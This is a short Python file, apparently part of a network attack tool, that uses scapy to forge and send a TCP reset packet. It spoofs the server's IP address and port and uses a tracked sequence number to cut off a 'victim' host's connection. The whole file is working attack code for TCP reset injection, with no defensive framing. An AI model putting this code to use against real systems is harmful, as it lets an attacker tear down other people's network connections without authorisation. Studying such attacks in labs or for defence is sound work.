from scapy.layers.inet import IP, TCP
from scapy.sendrecv import send

from datastructures import *

def send_reset(connection: Connection, iface):
    """
    Send a reset packet. Assumes all sequences numbers are up-to-date.
    """

    v = connection.victim
    s = connection.server

    reset_pkt = (
            IP(dst=v.ip, src=s.ip)
            / TCP(sport=s.port, dport=v.port, seq=connection.seq_to_victim, ack=0, flags="R")
    )
    send(reset_pkt, iface=iface)